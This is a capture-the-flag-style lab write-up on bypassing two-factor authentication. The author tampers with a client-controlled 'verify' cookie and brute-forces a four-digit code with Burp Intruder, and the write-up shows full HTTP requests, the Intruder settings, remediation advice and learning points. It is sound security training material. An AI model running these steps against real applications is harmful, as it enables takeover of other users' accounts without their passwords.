# Lab: 2FA Broken Logic

**Difficulty:** Practitioner  
**Vulnerability:** Multi-Factor Authentication (MFA) Bypass  
**Category:** Broken Authentication / Improper Authentication Logic

## 1. Vulnerability Overview

This lab demonstrates a flawed two-factor authentication implementation where the application trusts a client-controlled `verify` cookie to determine which user's MFA code should be verified.

After successfully authenticating with my own account (`wiener:peter`), I discovered that I could modify the `verify` cookie from `wiener` to `carlos`.

This allowed me to manipulate the identity associated with the MFA verification process without knowing Carlos's password.

The application did not properly bind the MFA verification process to the identity authenticated during the first authentication step. By exploiting this logic flaw and brute-forcing the four-digit MFA code, I was able to access Carlos's account.

## 2. Initial Authentication and Request Analysis

I started by logging in with the provided credentials:

```text
Username: wiener
Password: peter
```

After successful primary authentication, the application redirected me to `/login2`.

The login response contained:

```http
HTTP/1.1 302 Found
Location: /login2

Set-Cookie: verify=wiener; HttpOnly
Set-Cookie: session=<pre-authentication-session>; Secure; HttpOnly; SameSite=None
```

The application used the `verify` cookie to identify the account associated with the MFA verification process.

**Important observation:**

The `verify` cookie contained the username in plaintext and was controlled by the client. This suggested that the application might be trusting a client-side value instead of maintaining the MFA identity securely on the server.

## 3. Source and Sink Identification

| Component | Observation |
|---|---|
| Source | Client-controlled `verify` cookie |
| Original value | `wiener` |
| Modified value | `carlos` |
| MFA generation endpoint | `GET /login2` |
| MFA verification endpoint | `POST /login2` |
| Verification parameter | `mfa-code` |
| Successful destination | `/my-account?id=carlos` |

The same identity-related cookie was used during both MFA challenge generation and verification.

This provided an opportunity to change the target identity at both stages.

## 4. Exploitation

### Step 1 — Trigger Carlos's MFA Code Generation

I captured the following request after logging in as Wiener:

```http
GET /login2 HTTP/2
Host: <lab-host>

Cookie: session=<pre-auth-session>; verify=wiener
```

I sent this request to Repeater and modified the `verify` cookie:

```http
GET /login2 HTTP/2
Host: <lab-host>

Cookie: session=<pre-auth-session>; verify=carlos
```

I then sent the modified request.

This caused the application to process the MFA challenge in Carlos's identity context, despite having authenticated initially as Wiener.

The lab's email client could also be used to observe the generated MFA code.

**Why this step matters:**

Changing the cookie only during the verification request is not enough if a corresponding MFA challenge has not been generated for the target account.

Therefore, I first manipulated the challenge-generation request to establish Carlos's MFA verification context.

### Step 2 — Capture the MFA Verification Request

After returning to the browser, I continued using the Wiener login session and submitted an arbitrary MFA code.

This generated the legitimate verification request:

```http
POST /login2 HTTP/2
Host: <lab-host>

Cookie: session=<pre-auth-session>; verify=wiener
Content-Type: application/x-www-form-urlencoded

mfa-code=1111
```

I sent this request to Repeater.

Then I modified the cookie:

**Original:**
```http
Cookie: session=<pre-auth-session>; verify=wiener
```

**Modified:**
```http
Cookie: session=<pre-auth-session>; verify=carlos
```

The important point was that I retained the same pre-authentication session and changed only the identity represented by the `verify` cookie.

This meant that the application was now attempting to verify Carlos's MFA code using a session originally established through Wiener's primary authentication.

### Step 3 — Brute-force the Four-Digit MFA Code

Since the MFA code contained four digits, the possible numeric range was:

```text
0000–9999
```

I used Burp Suite Intruder to automate the testing process.

**Intruder Configuration:**

| Setting | Value |
|---|---|
| Attack type | Sniper |
| Payload position | `mfa-code` |
| Payload type | Numbers |
| From | 0 |
| To | 9999 |
| Step | 1 |
| Min integer digits | 4 |
| Max integer digits | 4 |

The request template was:

```http
POST /login2 HTTP/2
Host: <lab-host>

Cookie: session=<pre-auth-session>; verify=carlos
Content-Type: application/x-www-form-urlencoded

mfa-code=§0000§
```

Only the `mfa-code` parameter was selected as the payload position.

**Response Analysis:**

Invalid codes returned:

```http
HTTP/2 200 OK
```

The response body contained:

```html
<p class=is-warning>Incorrect security code</p>
```

A successful code produced a redirect:

```http
HTTP/2 302 Found
Location: /my-account?id=carlos
```

I used the response status code to distinguish successful authentication from invalid attempts.

### Important Troubleshooting Note

My first brute-force attempt returned only `200 OK` responses.

The mistake was that I had started brute-forcing without first triggering MFA code generation for Carlos.

I initially assumed that modifying `verify=carlos` in the POST request alone would be sufficient.

However, the correct sequence was:

1. Modify `verify` in `GET /login2` to trigger Carlos's MFA code generation.
2. Return to the Wiener authentication flow.
3. Capture the legitimate `POST /login2` request.
4. Change `verify=wiener` to `verify=carlos`.
5. Brute-force the four-digit MFA code using Intruder.

After following this sequence, the brute-force attack succeeded.

### Step 4 — Successful Authentication

Burp Intruder eventually identified the valid MFA code:

```text
1980
```

The successful request was:

```http
POST /login2 HTTP/2
Host: <lab-host>

Cookie: session=<pre-auth-session>; verify=carlos
Content-Type: application/x-www-form-urlencoded

mfa-code=1980
```

**Successful Response:**

```http
HTTP/2 302 Found
Location: /my-account?id=carlos

Set-Cookie: session=<new-authenticated-session>; Secure; HttpOnly; SameSite=None
```

The application issued a new session cookie and redirected me to:

```text
/my-account?id=carlos
```

I used the new authenticated session in the browser and successfully accessed Carlos's account.

**Result: LAB SOLVED**

## 5. Why the Vulnerability Worked

The primary issue was the application's trust in a client-controlled identity value.

A properly implemented MFA flow should maintain the relationship between:

- The user authenticated during the primary login.
- The pending MFA challenge.
- The submitted verification code.
- The resulting authenticated session.

In this lab, the application allowed the client to change the identity associated with the MFA process by modifying the `verify` cookie.

As a result, a session initiated through Wiener's credentials could be used to complete MFA verification for Carlos.

The issue was not simply a weak four-digit OTP. The fundamental vulnerability was the failure to securely bind the MFA process to the authenticated user's identity.

## 6. Impact

In a real application, similar implementation flaws could lead to:

- MFA bypass.
- Unauthorized account access.
- Account takeover without knowing the victim's password.
- Exposure of sensitive account information.
- Unauthorized actions performed with the victim's privileges.

The severity would depend on the application's authentication architecture, affected accounts, available functionality, and additional security controls.

## 7. Remediation

**1. Server-side MFA identity binding**

Never rely on a client-controlled cookie or parameter to determine which user is undergoing MFA verification.

Maintain the authenticated user's identity and pending MFA challenge in server-side session state.

**2. Bind MFA challenges to authentication sessions**

Each MFA challenge should be associated with the correct user account and the specific pre-authentication session that initiated it.

Changing a username or other client-side value must not change the challenge identity.

**3. Enforce OTP attempt limits**

Implement strict attempt limits and progressive delays for repeated MFA failures. Apply controls at the account, challenge, and session levels.

Avoid relying exclusively on permanent account lockouts, which can introduce denial-of-service risks.

**4. Expire and invalidate OTPs**

MFA codes should have a short validity period, be single-use, and become invalid after successful verification.

**5. Rotate session identifiers**

Issue a fresh authenticated session after successful MFA verification and invalidate the previous pre-authentication session.

## 8. Real-World Testing Workflow

When assessing an application's MFA implementation during an authorized engagement:

1. Capture the primary login response and identify how the application represents the pending MFA state.
2. Inspect cookies, request parameters, and redirects associated with the MFA flow.
3. Determine whether the MFA challenge is bound to the authenticated user's server-side session.
4. Using two accounts you control, test whether changing client-side identity values affects challenge generation or verification.
5. Verify whether the application accepts a challenge generated for one identity during another identity's authentication flow.
6. Review OTP expiration, attempt limits, session rotation, and replay protection.

For out-of-band testing, use only authorized test accounts and controlled email addresses. Do not brute-force or interfere with real users' MFA processes without explicit authorization.

## 9. Key Learning Points

- MFA security depends on correct implementation logic, not just OTP strength.
- A client-controlled username cookie must never determine the identity of an MFA challenge.
- MFA challenge generation and MFA verification are separate stages and both need to be examined.
- Primary authentication and secondary authentication must remain securely bound to the same identity.
- A `200 OK` response containing an invalid-code message and a `302` redirect can provide useful response differences during manual testing.
- Always understand the authentication sequence before automating a brute-force attack.

**Final Takeaway:**

An MFA implementation is only as strong as the logic connecting its authentication stages. Even when the OTP mechanism itself works correctly, improper identity binding can allow an attacker to bypass the intended security boundary.
